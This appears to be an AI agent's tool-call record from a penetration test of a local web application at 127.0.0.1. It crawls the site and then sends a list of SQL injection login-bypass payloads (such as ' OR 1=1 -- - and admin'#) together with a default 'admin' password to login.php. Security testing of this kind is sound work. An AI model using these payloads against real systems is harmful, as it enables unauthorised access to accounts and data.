# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"crawl_site_surface","params":{"ai-js":"yes","max-depth":3,"reqs-max":60,"timeout":10,"urls":"http://127.0.0.1:33003/"},"reason":"爬取站点发现全部页面与JS接口","tool_name":"simple_crawler"},{"identifier":"login_payload_variants","params":{"concurrent":1,"form":{"password":"{{params(p)}}","username":"{{params(u)}}"},"fuzztag":true,"max-body-size":1200,"max-requests":8,"method":"POST","timeout":10,"url":"http://127.0.0.1:33003/login.php","variables":{"p":["admin","x","x","x","x","x","x","x"],"u":["admin","admin' -- -","' OR 1=1 -- -","\" OR 1=1 -- -","admin\" -- -","' OR '1'='1","admin'#","admin' OR '1'='1'#"]}},"reason":"测试登录 SQL 注入多种载荷与默认口令","tool_name":"do_http_request"}],"identifier":"crawl_and_login_variants"}
```

